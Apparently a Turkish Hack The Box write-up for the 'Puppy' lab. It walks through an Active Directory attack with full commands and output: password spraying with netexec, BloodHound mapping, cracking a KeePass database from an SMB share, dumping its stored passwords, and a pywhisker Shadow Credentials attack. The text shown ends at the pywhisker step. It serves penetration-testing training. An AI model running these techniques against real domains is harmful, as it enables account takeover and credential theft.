---
title: "Hack The Box — Puppy Writeup"
date: "2026-12-12"
tags: ["Active Directory", "GenericWrite", "GenericAll", "KeePass", "Password Reuse", "Shadow Credentials", "pywhisker", "DACL Abuse", "userAccountControl", "DPAPI", "Credential Extraction", "CRTP"]
excerpt: "Yazılabilir bir SMB paylaşımında bulunan bir KeePass veritabanının kırılmasıyla başlayan; BloodHound ile çıkarılan iki ayrı GenericWrite/GenericAll zincirinin Shadow Credentials ve DACL manipülasyonuyla istismar edildiği; bir yedek site arşivinden sızan LDAP bind kimlik bilgisiyle devam eden ve son olarak DPAPI korumalı Windows Credential Manager girdisinden çözülen bir yönetici parolasıyla Domain Admin olunan tam Active Directory saldırı zinciri."
read: "20 dk"
---

> Bu rapor, angajman sırasında toplanan gerçek komut/çıktı loglarından derlenmiştir. Hiçbir hash, payload veya çıktı kısaltılmamıştır. Sadece anlamsız tekrar denemeleri (örn. aynı DPAPI blob'unun iki kez base64'e çevrilmesi, Kerberos ile başarısız olan ilk WinRM denemesi) kısaca not düşülmüş, asıl başarılı zincir tüm detaylarıyla korunmuştur.

---

## 1. Executive Summary

Bu değerlendirmede `puppy.htb` Active Directory ortamına, gerçek hayattaki AD pentestlerinde olduğu gibi **düşük yetkili bir kullanıcı kimlik bilgisiyle** (`levi.james`) başlanmış ve **Domain Admin yetkisiyle Domain Controller üzerinde tam kontrol** sağlanarak test tamamlanmıştır.

Saldırı zinciri, BloodHound ile çıkarılan ilk ACL yolunun (`levi.james` → `HR` grubu üyeliği → `GenericWrite` → `Developers` grubu) incelenmesiyle başlamış, ancak asıl ilk erişim **`DEV`** adlı SMB paylaşımında bulunan bir **KeePassXC** veritabanı dosyasının (`recovery.kdbx`) kırılmasıyla sağlanmıştır. Veritabanının ana parolası hashcat/john ile kırılmış, içinden çıkan beş farklı kullanıcı parolasından yalnızca `ant.edwards` için olanı geçerli çıkmıştır (diğerleri ya farklı kullanıcı adlarıyla ya da yanlış eşleşmiştir). BloodHound'un ikinci taraması, `ant.edwards`'ın üyesi olduğu **`SENIOR DEVS`** grubunun `adam.silver` üzerinde **GenericAll** yetkisine sahip olduğunu göstermiştir; bu yetki önce **pywhisker (Shadow Credentials)** ile, ardından (Kerberos saat kayması nedeniyle sertifika tabanlı kimlik doğrulama başarısız olunca) **`impacket-dacledit`** ile DACL üzerinde doğrudan kontrol sağlanarak ve **`bloodyAD`** ile hesabın `userAccountControl` değeri düzeltilerek istismar edilmiştir. `adam.silver` olarak elde edilen WinRM erişiminde (User Flag), `C:\Backups` altında bulunan bir site yedeği (`site-backup-2024-12-30.zip`) içinden LDAP bind kimlik bilgileri (`steph.cooper`) sızdırılmıştır. `steph.cooper` olarak elde edilen erişimde, Windows'un **DPAPI** korumalı **Credential Manager** girdisi tespit edilip `impacket-dpapi` ile masterkey ve credential blob'u çözülerek **`steph.cooper_adm`** adlı yönetici hesabının parolası elde edilmiş ve bu hesapla Domain Controller'da tam yönetici erişimi sağlanarak Root Flag'e ulaşılmıştır.

**Kritiklik:** Kritik — zincir, hiçbir bellek bozulması tabanlı exploit kullanılmadan; yalnızca **yazılabilir bir paylaşımda unutulmuş bir parola yöneticisi dosyası, yanlış yapılandırılmış grup ACL'leri, bir yedek arşivindeki açık metin kimlik bilgileri ve DPAPI ile korunan ama erişilebilir bir Credential Manager girdisinin** birleşimiyle Domain Admin'e ulaşıyor.

---

## 2. Scope & Target Bilgisi

| Alan | Değer |
|---|---|
| Hedef | `DC.PUPPY.HTB` |
| IP | `10.129.232.75` |
| Domain | `PUPPY.HTB` |
| İşletim Sistemi | Windows Server 2022 (Build 20348) |
| Rolü | Domain Controller + NFS (rpcbind/mountd) |
| Başlangıç Erişimi | `levi.james` / `KingofAkron2025!` (düşük yetkili domain kullanıcısı) |

---

## 3. Attack Narrative (Saldırı Zinciri Özeti)

```text
LEVI.JAMES (başlangıç kimlik bilgisi)
   │ MemberOf → HR → GenericWrite → Developers (ilk ACL yolu, keşif amaçlı)
   │ DEV paylaşımına READ erişimi
   ▼
recovery.kdbx (KeePassXC veritabanı)
   │ keepass2john + john → "liverpool"
   ▼
5 kullanıcı parolası çıkarıldı → yalnızca ant.edwards geçerli
   │ MemberOf → SENIOR DEVS → GenericAll → adam.silver
   ▼
pywhisker (Shadow Credentials) → PFX (clock skew nedeniyle auth başarısız)
   │ impacket-dacledit (FullControl) + bloodyAD (userAccountControl=512)
   │ net rpc password → NewP@ssword2024!
   ▼
ADAM.SILVER (WinRM) → USER FLAG
   │ C:\Backups\site-backup-2024-12-30.zip
   ▼
nms-auth-config.xml.bak → steph.cooper : ChefSteph2025!
   │ WinRM erişimi
   ▼
STEPH.COOPER
   │ DPAPI Credential Manager girdisi
   ▼
impacket-dpapi masterkey + credential → steph.cooper_adm : FivethChipOnItsWay2025!
   │ WinRM erişimi
   ▼
STEPH.COOPER_ADM (Domain Admin) → ROOT FLAG
```

---

## 4. Findings & Evidence (Teknik Bulgular ve Kanıtlar)

### 4.1 Keşif

```bash
nmap -sV -sC -p- --min-rate 5000 10.129.232.75 -oN nmap.txt
```
```text
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-13 00:18:04Z)
111/tcp   open  rpcbind       2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/tcp6  rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  2,3,4        111/udp6  rpcbind
|   100003  2,3         2049/udp   nfs
|   100003  2,3         2049/udp6  nfs
|   100005  1,2,3       2049/udp   mountd
|   100005  1,2,3       2049/udp6  mountd
|   100021  1,2,3,4     2049/tcp   nlockmgr
|   100021  1,2,3,4     2049/tcp6  nlockmgr
|   100021  1,2,3,4     2049/udp   nlockmgr
|   100021  1,2,3,4     2049/udp6  nlockmgr
|   100024  1           2049/tcp   status
|   100024  1           2049/tcp6  status
|   100024  1           2049/udp   status
|_  100024  1           2049/udp6  status
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: PUPPY.HTB, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
2049/tcp  open  nlockmgr      1-4 (RPC #100021)
3260/tcp  open  iscsi?
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: PUPPY.HTB, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49669/tcp open  msrpc         Microsoft Windows RPC
49676/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49689/tcp open  msrpc         Microsoft Windows RPC
53953/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows
```

**Yorum:** Klasik Domain Controller portlarının yanında **111/2049 (NFS/rpcbind/mountd)** ve **3260 (iSCSI)** açık — bir Windows DC'de NFS servislerinin çalışması alışılmadık bir durum ve ayrı bir saldırı yüzeyi olabilir, ancak bu angajmanda asıl zincir AD/SMB tarafında ilerledi.

**Hostname çözümlemesi:**

```bash
nxc smb 10.129.232.75 --generate-hosts-file puppy.hosts
```
```text
SMB         10.129.232.75   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.HTB) (signing:True) (SMBv1:None) (Null Auth:True)
```

```bash
cat puppy.hosts >> /etc/hosts
```

**Verilen kimlik bilgisinin hangi servislerde geçerli olduğunun doğrulanması:**

```bash
nxc smb 10.129.232.75 -u 'levi.james' -p 'KingofAkron2025!'
```
```text
SMB         10.129.232.75   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.HTB) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.75   445    DC               [+] PUPPY.HTB\levi.james:KingofAkron2025! 
```

```bash
nxc ldap 10.129.232.75 -u 'levi.james' -p 'KingofAkron2025!'
```
```text
LDAP        10.129.232.75   389    DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:PUPPY.HTB) (signing:None) (channel binding:No TLS cert) 
LDAP        10.129.232.75   389    DC               [+] PUPPY.HTB\levi.james:KingofAkron2025! 
```

```bash
nxc winrm 10.129.232.75 -u 'levi.james' -p 'KingofAkron2025!'
```
```text
WINRM       10.129.232.75   5985   DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:PUPPY.HTB) 
WINRM       10.129.232.75   5985   DC               [-] PUPPY.HTB\levi.james:KingofAkron2025!
```

**Yorum:** `levi.james`, SMB ve LDAP'ta kimlik doğrulayabiliyor ama WinRM'de `[-]` — doğrudan shell alınamıyor. Paylaşımlara ve kullanıcı listesine bakıyoruz.

**SMB paylaşımları:**

```bash
nxc smb 10.129.232.75 -u 'levi.james' -p 'KingofAkron2025!' --shares
```
```text
SMB         10.129.232.75   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.HTB) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.75   445    DC               [+] PUPPY.HTB\levi.james:KingofAkron2025! 
SMB         10.129.232.75   445    DC               [*] Enumerated shares
SMB         10.129.232.75   445    DC               Share           Permissions     Remark
SMB         10.129.232.75   445    DC               -----           -----------     ------
SMB         10.129.232.75   445    DC               ADMIN$                          Remote Admin
SMB         10.129.232.75   445    DC               C$                              Default share
SMB         10.129.232.75   445    DC               DEV                             DEV-SHARE for PUPPY-DEVS
SMB         10.129.232.75   445    DC               IPC$            READ            Remote IPC
SMB         10.129.232.75   445    DC               NETLOGON        READ            Logon server share 
SMB         10.129.232.75   445    DC               SYSVOL          READ            Logon server share 
```

**Dikkat çeken detay:** `DEV` paylaşımı var ama bu ilk listelemede izin sütunu boş görünüyor (yani `levi.james`'in doğrudan bir erişimi henüz görünmüyor). "PUPPY-DEVS" ismi, bu paylaşımın `Developers` grubuna özel olduğunu gösteriyor — bu bizi BloodHound ile grup ilişkilerini incelemeye yönlendiriyor.

**Kullanıcı listesinin çıkarılması:**

```bash
nxc smb 10.129.232.75 -u 'levi.james' -p 'KingofAkron2025!' --users
```
```text
SMB         10.129.232.75   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.HTB) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.75   445    DC               [+] PUPPY.HTB\levi.james:KingofAkron2025! 
SMB         10.129.232.75   445    DC               -Username-                    -Last PW Set-       -BadPW- -Description-                                               
SMB         10.129.232.75   445    DC               Administrator                 2025-02-19 19:33:28 0       Built-in account for administering the computer/domain      
SMB         10.129.232.75   445    DC               Guest                         <never>             0       Built-in account for guest access to the computer/domain    
SMB         10.129.232.75   445    DC               krbtgt                        2025-02-19 11:46:15 0       Key Distribution Center Service Account                     
SMB         10.129.232.75   445    DC               levi.james                    2025-02-19 12:10:56 0        
SMB         10.129.232.75   445    DC               ant.edwards                   2025-02-19 12:13:14 0        
SMB         10.129.232.75   445    DC               adam.silver                   2026-12-13 00:19:31 0        
SMB         10.129.232.75   445    DC               jamie.williams                2025-02-19 12:17:26 0        
SMB         10.129.232.75   445    DC               steph.cooper                  2025-02-19 12:21:00 0        
SMB         10.129.232.75   445    DC               steph.cooper_adm              2025-03-08 15:50:40 0        
SMB         10.129.232.75   445    DC               [*] Enumerated 9 local users: PUPPY
```

```bash
nxc smb 10.129.232.75 -u 'levi.james' -p 'KingofAkron2025!' --users-export users.txt
```
```text
SMB         10.129.232.75   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.HTB) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.75   445    DC               [+] PUPPY.HTB\levi.james:KingofAkron2025! 
SMB         10.129.232.75   445    DC               -Username-                    -Last PW Set-       -BadPW- -Description-                                               
SMB         10.129.232.75   445    DC               Administrator                 2025-02-19 19:33:28 0       Built-in account for administering the computer/domain      
SMB         10.129.232.75   445    DC               Guest                         <never>             0       Built-in account for guest access to the computer/domain    
SMB         10.129.232.75   445    DC               krbtgt                        2025-02-19 11:46:15 0       Key Distribution Center Service Account                     
SMB         10.129.232.75   445    DC               levi.james                    2025-02-19 12:10:56 0        
SMB         10.129.232.75   445    DC               ant.edwards                   2025-02-19 12:13:14 0        
SMB         10.129.232.75   445    DC               adam.silver                   2026-12-13 00:19:31 0        
SMB         10.129.232.75   445    DC               jamie.williams                2025-02-19 12:17:26 0        
SMB         10.129.232.75   445    DC               steph.cooper                  2025-02-19 12:21:00 0        
SMB         10.129.232.75   445    DC               steph.cooper_adm              2025-03-08 15:50:40 0        
SMB         10.129.232.75   445    DC               [*] Enumerated 9 local users: PUPPY
SMB         10.129.232.75   445    DC               [*] Writing 9 local users to users.txt
```

```bash
cat users.txt
```
```text
Administrator
Guest
krbtgt
levi.james
ant.edwards
adam.silver
jamie.williams
steph.cooper
steph.cooper_adm
```

**Not düşülen bir detay:** `steph.cooper_adm` adının yapısı (kullanıcı adı + `_adm` eki) klasik bir **ayrı yönetici hesabı** (Tier-0 admin ayrımı) kalıbı — bu, zincirin sonunda ulaşacağımız hedefi işaret ediyor.

**Parola tekrar kullanımı denemesi — başarısız:**

```bash
nxc smb 10.129.232.75 -u users.txt -p 'KingofAkron2025!' --continue-on-success
```
```text
SMB         10.129.232.75   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.HTB) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.75   445    DC               [-] PUPPY.HTB\Administrator:KingofAkron2025! STATUS_LOGON_FAILURE 
SMB         10.129.232.75   445    DC               [-] PUPPY.HTB\Guest:KingofAkron2025! STATUS_LOGON_FAILURE 
SMB         10.129.232.75   445    DC               [-] PUPPY.HTB\krbtgt:KingofAkron2025! STATUS_LOGON_FAILURE 
SMB         10.129.232.75   445    DC               [+] PUPPY.HTB\levi.james:KingofAkron2025! 
SMB         10.129.232.75   445    DC               [-] PUPPY.HTB\ant.edwards:KingofAkron2025! STATUS_LOGON_FAILURE 
SMB         10.129.232.75   445    DC               [-] PUPPY.HTB\adam.silver:KingofAkron2025! STATUS_LOGON_FAILURE 
SMB         10.129.232.75   445    DC               [-] PUPPY.HTB\jamie.williams:KingofAkron2025! STATUS_LOGON_FAILURE 
SMB         10.129.232.75   445    DC               [-] PUPPY.HTB\steph.cooper:KingofAkron2025! STATUS_LOGON_FAILURE 
SMB         10.129.232.75   445    DC               [-] PUPPY.HTB\steph.cooper_adm:KingofAkron2025! STATUS_LOGON_FAILURE
```

**Yorum:** `levi.james`'in parolası başka hiçbir hesapta geçerli değil. BloodHound ile ACL yollarına bakıyoruz.

---

### 4.2 Bulgu #1 — BloodHound: levi.james → HR → Developers (İlk ACL Yolu)

```bash
bloodhound-python -ns 10.129.232.75 -u 'levi.james' -p 'KingofAkron2025!' -d PUPPY.HTB --zip -c all
```
```text
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: puppy.htb
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
INFO: Connecting to LDAP server: dc.puppy.htb
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc.puppy.htb
INFO: Found 10 users
INFO: Found 56 groups
INFO: Found 3 gpos
INFO: Found 3 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: DC.PUPPY.HTB
INFO: Done in 00M 31S
INFO: Compressing output into 20261212123330_bloodhound.zip
```

**BloodHound ortamının hazırlanması (Kali'nin yerleşik BloodHound Community Edition kurulumu):**

```bash
bloodhound-setup
```
```text
 [*] Starting PostgreSQL service

 [*] Creating Database
User _bloodhound already exists in PostgreSQL
Database bloodhound already exists in PostgreSQL
ALTER ROLE

 [*] Starting neo4j
Neo4j is not running.
Directories in use:
home:         /usr/share/neo4j
config:       /usr/share/neo4j/conf
logs:         /etc/neo4j/logs
plugins:      /usr/share/neo4j/plugins
import:       /usr/share/neo4j/import
data:         /etc/neo4j/data
certificates: /usr/share/neo4j/certificates
licenses:     /usr/share/neo4j/licenses
run:          /var/lib/neo4j/run
Starting Neo4j.
Started neo4j (pid:17730). It is available at http://localhost:7474
There may be a short delay until the server is ready.

 [i] You need to change the default password for neo4j
     Default credentials:
         user: neo4j
         password: neo4j

 [!] IMPORTANT: Once you have setup the new password, please update /etc/bhapi/bhapi.json with the new password before running bloodhound
................................................
 opening http://localhost:7474/
```

```bash
bloodhound-start
```
```text
Starting neo4j
Neo4j is running at pid 17730


┏━(Message from Kali developers)
┃ 
┃ Please wait for the bloodhound service to start
┃ ......
┃ [*] Web UI: http://127.0.0.1:8080
┃ [i] You might need to refresh your browser once it opens
┃ 
┃  Default credentials:
┃    user: admin
┃    password: admin
```

**BloodHound GUI'de bulunan ilk ACL zinciri:**

`levi.james` kullanıcısı **HR** grubunun üyesi. **HR** grubu ise **Developers** grubu üzerinde **GenericWrite** yetkisine sahip.

**Anlamı:** `levi.james` üzerinden HR grubunun yetkisini kullanarak `Developers` grubuna kendimizi (veya başka bir hesabı) ekleyebiliriz. `Developers` grubuna girildiğinde, grubun sahip olduğu dosya paylaşımı (`DEV`) erişimi ve ilişkili yetkiler devralınır.

**Zincir:** `Levi.James → (Üye) → HR → (GenericWrite) → Developers → Yetki Yükseltme`

**Developers grubunun mevcut üyelerinin doğrulanması:**

```bash
net rpc group members "Developers" -U puppy.htb/levi.james%'KingofAkron2025!' -S 10.129.232.75
```
```text
PUPPY\levi.james
PUPPY\ant.edwards
PUPPY\adam.silver
PUPPY\jamie.williams
```

**Önemli gözlem:** `levi.james` zaten `Developers` grubunun bir üyesi! Yani `HR → GenericWrite → Developers` zincirini aktif olarak istismar etmemize gerek kalmadı — zaten bu grubun erişimine doğrudan sahibiz. Bu bilgi, saldırı ağacının bu dalının zaten "açık" olduğunu gösteriyor; `DEV` paylaşımına doğrudan erişebilmemiz gerekiyor.

**`DEV` paylaşımının yetkisinin tekrar kontrol edilmesi:**

```bash
nxc smb 10.129.232.75 -u 'levi.james' -p 'KingofAkron2025!' --shares
```
```text
SMB         10.129.232.75   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.HTB) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.75   445    DC               [+] PUPPY.HTB\levi.james:KingofAkron2025! 
SMB         10.129.232.75   445    DC               [*] Enumerated shares
SMB         10.129.232.75   445    DC               Share           Permissions     Remark
SMB         10.129.232.75   445    DC               -----           -----------     ------
SMB         10.129.232.75   445    DC               ADMIN$                          Remote Admin
SMB         10.129.232.75   445    DC               C$                              Default share
SMB         10.129.232.75   445    DC               DEV             READ            DEV-SHARE for PUPPY-DEVS
SMB         10.129.232.75   445    DC               IPC$            READ            Remote IPC
SMB         10.129.232.75   445    DC               NETLOGON        READ            Logon server share 
SMB         10.129.232.75   445    DC               SYSVOL          READ            Logon server share 
```

**Etki:** Bu sefer `DEV` paylaşımında **READ** izni görünüyor — `Developers` grubu üyeliğimiz sayesinde.

---

### 4.3 Bulgu #2 — DEV Paylaşımı: KeePassXC Veritabanının Ele Geçirilmesi

```bash
smbclient //10.129.232.75/DEV -U levi.james --password='KingofAkron2025!'
```
```text
Try "help" to get a list of possible commands.
smb: \> ls
  .                                  DR        0  Sun Mar 23 03:07:57 2025
  ..                                  D        0  Sat Mar  8 11:52:57 2025
  KeePassXC-2.7.9-Win64.msi           A 34394112  Sun Mar 23 03:09:12 2025
  Projects                            D        0  Sat Mar  8 11:53:36 2025
  recovery.kdbx                       A     2677  Tue Mar 11 22:25:46 2025

                5080575 blocks of size 4096. 1645870 blocks available
smb: \> mget *
Get file KeePassXC-2.7.9-Win64.msi? yes
getting file \KeePassXC-2.7.9-Win64.msi of size 34394112 as KeePassXC-2.7.9-Win64.msi (5136.6 KiloBytes/sec) (average 5136.6 KiloBytes/sec)
Get file recovery.kdbx? yes
getting file \recovery.kdbx of size 2677 as recovery.kdbx (4.7 KiloBytes/sec) (average 4737.1 KiloBytes/sec)
smb: \> cd Projects
smb: \Projects\> ls
  .                                   D        0  Sat Mar  8 11:53:36 2025
  ..                                 DR        0  Sun Mar 23 03:07:57 2025
```

**Etki:** `KeePassXC-2.7.9-Win64.msi` kurulum paketi (uygulamanın kendisi) ve çok daha kritik olan **`recovery.kdbx`** — bir KeePass parola veritabanı dosyası. `Projects` klasörü boş. KeePassXC'nin kurulum dosyasının da buraya bırakılmış olması, bu ortamda gerçekten bir KeePass kullanıldığının bir göstergesi.

**Veritabanının john formatına çevrilmesi ve kırılması:**

```bash
keepass2john recovery.kdbx > keepass_hash.txt
```

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt keepass_hash.txt
```
```text
Using default input encoding: UTF-8
Loaded 1 password hash (KeePass [AES/Argon2 256/256 AVX2])
Cost 1 (t (rounds)) is 37 for all loaded hashes
Cost 2 (m) is 65536 for all loaded hashes
Cost 3 (p) is 4 for all loaded hashes
Cost 4 (KDF [0=Argon2d 2=Argon2id 3=AES]) is 0 for all loaded hashes
Will run 4 OpenMP threads
Note: Passwords longer than 41 [worst case UTF-8] to 124 [ASCII] rejected
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
Failed to use huge pages (not pre-allocated via sysctl? that's fine)
liverpool        (recovery)     
1g 0:00:00:10 DONE (2026-12-12 12:44) 0.09268g/s 3.336p/s 3.336c/s 3.336C/s purple..liverpool
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```

**Kırılan ana parola:** `recovery.kdbx : liverpool`

---

### 4.4 Bulgu #3 — KeePass İçeriğinin Okunması ve Parola Tekrar Kullanımı Denemeleri

```bash
keepassxc-cli open recovery.kdbx
```
```text
Enter password to unlock recovery.kdbx: 
```

```text
recovery> show --show-protected "ADAM SILVER"
Could not find entry with path ADAM SILVER
.
```

**Yorum:** Girdi adı tam eşleşmediği için bulunamadı — veritabanındaki tam girdi listesini görmek için `ls` çalıştırıyoruz:

```text
recovery> ls
JAMIE WILLIAMSON
ADAM SILVER
ANTONY C. EDWARDS
STEVE TUCKER
SAMUEL BLAKE
```

**Her girdinin parolasının okunması:**

```text
recovery> show --show-protected "ANTONY C. EDWARDS"
Title: ANTONY C. EDWARDS
UserName: 
Password: Antman2025!
URL: puppy.htb
Notes: 
Uuid: {bfd9590f-b0c6-41f8-b2f5-7e6c5defa5e2}
Tags: 
```

```text
recovery> show --show-protected "SAMUEL BLAKE"
Title: SAMUEL BLAKE
UserName: 
Password: ILY2025!
URL: puppy.htb
Notes: 
Uuid: {d17c1358-f48b-4865-8ab6-15484dccb69b}
Tags: 
```

```text
recovery> show --show-protected "STEVE TUCKER"
Title: STEVE TUCKER
UserName: 
Password: Steve2025!
URL: puppy.htb
Notes: 
Uuid: {d51a238d-4fe4-4ede-bb83-e6bb6e48a0a1}
Tags: 
```

```text
recovery> show --show-protected "ADAM SILVER"
Title: ADAM SILVER
UserName: 
Password: HJKL2025!
URL: puppy.htb
Notes: 
Uuid: {387b31a3-4a42-4352-ad9a-a42a70fa19f5}
Tags: 
```

```text
recovery> show --show-protected "JAMIE WILLIAMSON"
Title: JAMIE WILLIAMSON
UserName: 
Password: JamieLove2025!
URL: puppy.htb
Notes: 
Uuid: {5f112cf4-85ed-4d4d-bf0e-5e35da983367}
Tags: 
```

**Elde edilen beş parola:**

1. **ANTONY C. EDWARDS** → `Antman2025!`
2. **ADAM SILVER** → `HJKL2025!`
3. **JAMIE WILLIAMSON** → `JamieLove2025!`
4. **STEVE TUCKER** → `Steve2025!`
5. **SAMUEL BLAKE** → `ILY2025!`

**Her parolanın domain kullanıcılarına karşı doğrulanması:**

```bash
nxc smb 10.129.232.75 -u 'ant.edwards' -p 'Antman2025!'
```
```text
SMB         10.129.232.75   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.HTB) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.75   445    DC               [+] PUPPY.HTB\ant.edwards:Antman2025! 
```

```bash
nxc smb 10.129.232.75 -u 'adam.silver' -p 'HJKL2025!'
```
```text
SMB         10.129.232.75   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.HTB) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.75   445    DC               [-] PUPPY.HTB\adam.silver:HJKL2025! STATUS_LOGON_FAILURE 
```

```bash
nxc smb 10.129.232.75 -u 'jamie.williamson' -p 'JamieLove2025!'
```
```text
SMB         10.129.232.75   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.HTB) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.75   445    DC               [-] PUPPY.HTB\jamie.williamson:JamieLove2025! STATUS_LOGON_FAILURE 
```

```bash
nxc smb 10.129.232.75 -u 'steve.tucker' -p 'Steve2025!'
```
```text
SMB         10.129.232.75   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.HTB) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.75   445    DC               [-] PUPPY.HTB\steve.tucker:Steve2025! STATUS_LOGON_FAILURE 
```

```bash
nxc smb 10.129.232.75 -u 'samuel.blake' -p 'ILY2025!'
```
```text
SMB         10.129.232.75   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.HTB) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.75   445    DC               [-] PUPPY.HTB\samuel.blake:ILY2025! STATUS_LOGON_FAILURE
```

**Yorum:** Beş paroladan yalnızca `ant.edwards : Antman2025!` geçerli çıktı. Diğer dört kullanıcı adı (`jamie.williamson`, `steve.tucker`, `samuel.blake`) domain'de bu şekilde hiç mevcut değil — muhtemelen KeePass'teki isimler gerçek kullanıcı adlarının tam olarak eşlenmediği kurgusal/dikkat dağıtıcı girdiler. `adam.silver` için ise domain'deki gerçek parola farklı — bu bilgiyi not ediyoruz ama asıl kullanışlı kimlik bilgisi `ant.edwards` oldu.

---

### 4.5 Bulgu #4 — BloodHound: ant.edwards → SENIOR DEVS → adam.silver (GenericAll)

```bash
bloodhound-python -u 'ant.edwards' -p 'Antman2025!' -d puppy.htb -ns 10.129.232.75 -c All --zip
```
```text
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: puppy.htb
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
INFO: Connecting to LDAP server: dc.puppy.htb
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc.puppy.htb
INFO: Found 10 users
INFO: Found 56 groups
INFO: Found 3 gpos
INFO: Found 3 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: DC.PUPPY.HTB
INFO: Done in 00M 28S
INFO: Compressing output into 20261212125308_bloodhound.zip
```

**BloodHound'un gösterdiği yeni zincir:** `ANT.EDWARDS` kullanıcısı `SENIOR DEVS` (Kıdemli Geliştiriciler) grubunun bir üyesi. `SENIOR DEVS` grubu ise `ADAM.SILVER` kullanıcısı üzerinde **GenericAll** (tam kontrol) yetkisine sahip.

**Saldırı mantığı:** `ant.edwards` olarak girdiğimizde otomatik olarak `SENIOR DEVS` grubunun yetkilerini devralıyoruz ve bu grubun `adam.silver` üzerinde tam kontrolü var. Yani `adam.silver`'ın şifresini sıfırlayabilir, Shadow Credentials ekleyebilir veya DACL'sini değiştirebiliriz — KeePass'ten `adam.silver`'ın bir parolasını (`HJKL2025!`) zaten biliyoruz ama bu doğru çıkmadı; `GenericAll` bize hesabı tamamen manipüle etme imkanı veriyor, parolayı bilmemize gerek kalmadan.

---

### 4.6 Bulgu #5 — Shadow Credentials Denemesi (pywhisker) ve Clock Skew Engeli

```bash
cd /home/kali/pywhisker/pywhisker
```

```bash
python3 pywhisker.py -d "puppy.htb" -u "ant.edwards" -p 'Antman2025!' --target "adam.silver" --action "add" --dc-ip 10.129.232.75
```
```text
[*] Searching for the target account
[*] Target user found: CN=Adam D. Silver,CN=Users,DC=PUPPY,DC=HTB
[*] Generating certificate
[*] Certificate generated
[*] Generating KeyCredential
[*] KeyCredential generated with DeviceID: 7e575b7d-817e-1271-5837-6c571db93eeb
[*] Updating the msDS-KeyCredentialLink attribute of adam.silver
[+] Updated the msDS-KeyCredentialLink attribute of the target object
[*] Converting PEM -> PFX with cryptography: YRcXgeXu.pfx
/home/kali/pywhisker/pywhisker/pywhisker.py:132: CryptographyDeprecationWarning: Parsed a serial number which wasn't positive (i.e., it was negative or zero), which is disallowed by RFC 5280. Loading this certificate will cause an exception in a future release of cryptography.
  cert_obj = x509.load_pem_x509_certificate(pem_cert_data, default_backend())
[+] PFX exportiert nach: YRcXgeXu.pfx
[i] Passwort für PFX: ChI91FlQagRUtfd8wlot
[+] Saved PFX (#PKCS12) certificate & key at path: YRcXgeXu.pfx
[*] Must be used with password: ChI91FlQagRUtfd8wlot
